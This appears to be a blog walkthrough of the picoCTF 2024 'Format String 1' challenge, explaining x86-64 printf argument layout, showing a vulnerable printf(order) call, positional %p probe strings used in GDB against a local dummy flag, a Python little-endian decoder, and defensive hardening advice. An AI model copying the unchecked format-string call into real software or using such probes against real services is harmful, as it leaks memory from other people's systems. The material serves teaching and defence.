---
title: "picoCTF 2024 — Format String 1"
description: "Educational binary analysis walkthrough for picoCTF 2024 Format String 1: inspecting 64-bit stack arguments via format specifiers and decoding little-endian hex strings."
pubDate: "2025-10-04"
slug: "picoctf-2024-format-string-1"
category: "Pwn"
series: "picoctf"
seriesOrder: 5
difficulty: "Intermediate"
tags: ["picoctf", "pwn", "format-string", "gdb", "encoding", "x86-64"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 5
---

# picoCTF 2024 — Format String 1

Compile `printf(order)` with `-Wformat-security` and GCC immediately flags a build error—yet plenty of legacy C binaries still ship without that check enabled. Even when stack canaries, NX, and ASLR block control-flow hijacking, passing an untrusted buffer directly as `printf`'s format string turns the function's own variadic argument walker into a read primitive across the caller's stack frame. That exact ABI behavior is what **picoCTF 2024 — Format String 1** isolates.

![Suisei Format String](/assets/images/manpage/suipad.gif)

## Challenge Context

> *"Patrick and SpongeBob were really happy with those orders you made for them, but now they're curious about the secret menu."*

The challenge provides `format-string-1.c` alongside a 64-bit ELF binary. At startup, the program opens `flag.txt` and copies its contents into a stack-allocated character array inside `main()`. It then prompts for an order string, reads user input into a separate stack buffer, and passes that buffer directly to `printf(buf)` instead of supplying a fixed `"%s"` format literal.

---

## Source Inspection & System V AMD64 ABI

To understand why `%p` leaks stack variables, look at how `printf` resolves variadic arguments under the **System V AMD64 ABI** on Linux:

1. **Argument 1 (`RDI`):** holds the format string pointer itself (`order`).
2. **Arguments 2–6 (`RSI`, `RDX`, `RCX`, `R8`, `R9`):** `printf` reads the first five format specifiers (`%1$p` through `%5$p`) from these five integer registers (assuming no floating-point `XMM` specifiers like `%f`).
3. **Argument 7 onward (`RSP`, `RSP+8`, ...):** once the five register slots are exhausted, every subsequent specifier walks sequentially up the 64-bit stack in 8-byte increments (`%6$p`, `%7$p`, ...).

```text
printf(order) Argument Indexing (x86-64 SysV ABI)
+----------+------------------+---------------------------------------+
| Index    | Storage Location | What %N$p Prints                      |
+----------+------------------+---------------------------------------+
| (fmt)    | RDI              | Pointer to user-controlled `order`    |
| %1$p-%5$p| RSI,RDX,RCX,R8,R9| Leftover caller register values       |
| %6$p     | [RSP + 0x00]     | Top of caller stack frame             |
| ...      | ...              | Saved registers / local variables     |
| %14$p+   | [RSP + 0x40...]  | Local `char flag[64]` ASCII bytes     |
+----------+------------------+---------------------------------------+
```

Look at the difference between the vulnerable call and the intended safe call in C:

```c
// Vulnerable: user-controlled input is parsed as format directives
char flag[64];
char order[1024];
fgets(order, sizeof(order), stdin);
printf(order); // Missing "%s" allows %p / %lx / %n specifiers

// Safe: format string is a compile-time literal
printf("%s", order);
```

Because `flag` is a local `char[64]` array in `main()`, its ASCII bytes sit directly on the stack at a predictable 8-byte aligned offset relative to `RSP` at the moment `printf` is called. Note also why `%p` is much safer for probing than `%s`: `%s` dereferences whatever 64-bit value sits in that slot as a pointer, which immediately segfaults (`SIGSEGV`) if the slot holds ASCII text, small integers, or `0`, whereas `%p` prints the raw 64-bit word verbatim.

---

## Probing the Stack with Positional Specifiers

Before connecting to the challenge container, verify the stack layout locally in GDB using a dummy `flag.txt` file containing a test marker such as `picoCTF{lab_demo_example}`.

```bash
$ echo 'picoCTF{lab_demo_example}' > flag.txt
$ gdb -q ./format-string-1
(gdb) break printf
(gdb) run <<< '%1$p.%6$p.%14$p.%15$p'
Breakpoint 1, __printf (format=0x7fffffffdc20 "%1$p.%6$p.%14$p.%15$p")
(gdb) x/16gx $rsp
0x7fffffffdc18: 0x0000555555555320  0x7b4654436f636970
0x7fffffffdc28: 0x6f6d65645f62616c  0x656c706d6178655f
0x7fffffffdc38: 0x0000000000000a7d  0x00007fffffffdd50
```

Two details stand out in that memory dump:
- **Positional specifiers (`%N$p`):** Instead of printing dozens of sequential `%p` tokens, POSIX `printf` supports `$` indexing. `%6$p` reads the first 8-byte value on the stack (right after the 5 register slots), and `%14$p` through `%18$p` jump straight to the region holding `flag`. Note one constraint from `glibc` `printf`: positional and non-positional specifiers cannot be mixed inside the same format string, and the maximum `$` index depends on `NL_ARGMAX` (4096 on Linux), which is more than enough for stack inspection.
- **Little-endian byte ordering:** x86-64 stores the least significant byte at the lowest memory address. The 8-byte string `"picoCTF{"` (`70 69 63 6f 43 54 46 7b`) therefore prints as `0x7b4654436f636970` when read as a single 64-bit integer.

Sending a short positional probe to the lab binary confirms the exact contiguous slots holding the ASCII string:

```text
Give me your order and I'll read it back to you:
%14$p.%15$p.%16$p.%17$p.%18$p
Here's your order:
0x7b4654436f636970.0x6f6d65645f62616c.0x656c706d6178655f.0x0000000000000a7d.0x7fffffffdd50
```

Slots `14` through `17` contain printable ASCII bytes (`0x20`–`0x7e`) plus the closing brace and newline (`0x7d`, `0x0a`), while slot `18` transitions back into a stack frame pointer (`0x7fffffff...` or a randomized ASLR stack address). Notice also that slot `17` contains `0x0a` from `fgets` / `flag.txt`—if the remote file omits a trailing newline or has a longer flag, the closing `0x7d` (`'}'`) may appear in slot `18` or `19`.

---

## Reconstructing Little-Endian Words in Python

Manually reversing hex pairs is error-prone—especially when a 64-bit word has leading null bytes omitted by `%p` or returns `(nil)` on a zeroed stack slot. Using Python's `int.to_bytes(8, "little")` handles zero-padding and byte swapping cleanly in one step:

```python
def decode_le_slots(tokens: list[str]) -> str:
    """Decode 64-bit little-endian %p hex tokens into printable ASCII."""
    chunks: list[bytes] = []
    for raw in tokens:
        token = raw.strip()
        if not token or token == "(nil)":
            continue
        value = int(token, 16)
        chunks.append(value.to_bytes(8, byteorder="little"))
    # Split at the first NUL terminator so trailing stack garbage isn't printed
    joined = b"".join(chunks).split(b"\x00", 1)[0]
    return joined.decode("ascii", errors="replace")

lab_sample = [
    "0x7b4654436f636970",
    "0x6f6d65645f62616c",
    "0x656c706d6178655f",
    "0x0000000000000a7d",
]
print(decode_le_slots(lab_sample))
# Output: picoCTF{lab_demo_example}
```

If an instance shifts stack offsets slightly due to compiler stack-slot packing, `-fstack-protector-strong` canary placement, or environment variables changing `RSP` alignment, widen the probe window (for example `%12$p` through `%22$p`) and slice starting from the `0x7b4654436f636970` (`picoCTF{`) marker. Be careful with buffer size if you send a wide probe: every `%14$p.` token is six bytes, so even probing twenty slots fits well inside `char order[1024]`.

---

## Defensive Hardening, Static Analysis & Compiler Guardrails

Format string bugs are completely preventable across source code, static analysis, and build pipelines:

- **Fixed format literals:** Always write `printf("%s", buf)`, `fputs(buf, stdout)`, or `puts(buf)` when printing dynamic strings. Never pass a non-constant `char *` as the format argument.
- **Compiler enforcement:** Compile C/C++ targets with `-Wall -Wformat=2 -Werror=format-security`. Modern GCC and Clang reject non-literal format strings as hard build failures under `-Werror=format-security`.
- **SAST / CI gates:** Enable Semgrep (`c.lang.security.audit.format-string`) or CodeQL format-string queries in pull-request checks so unsafe wrappers around `snprintf`, `vprintf`, or `syslog` get caught even when compiler flags are overridden by third-party Makefiles.
- **Runtime hardening (`_FORTIFY_SOURCE=2` / `3`):** Distributions built with `-D_FORTIFY_SOURCE=2` route `printf` through `__printf_chk`, which aborts if `%n` appears inside a writable format string—though note that read-only specifiers like `%p` and `%s` still leak memory unless fixed in source.
- **Avoid staging secrets on the stack:** Zero sensitive buffers (`explicit_bzero`) immediately after use rather than leaving long-lived secrets sitting in `main()`'s stack frame.

---

## Wrap-Up

Tracing how `printf` walks `RSI..R9` and `RSP` makes Format String 1 click immediately—and shows why `-Werror=format-security` belongs in every C/C++ CI build.

Until next time — **Otsumachi!!** 💙☄️✨

![Cinema](/assets/images/suisei/chibi.gif)
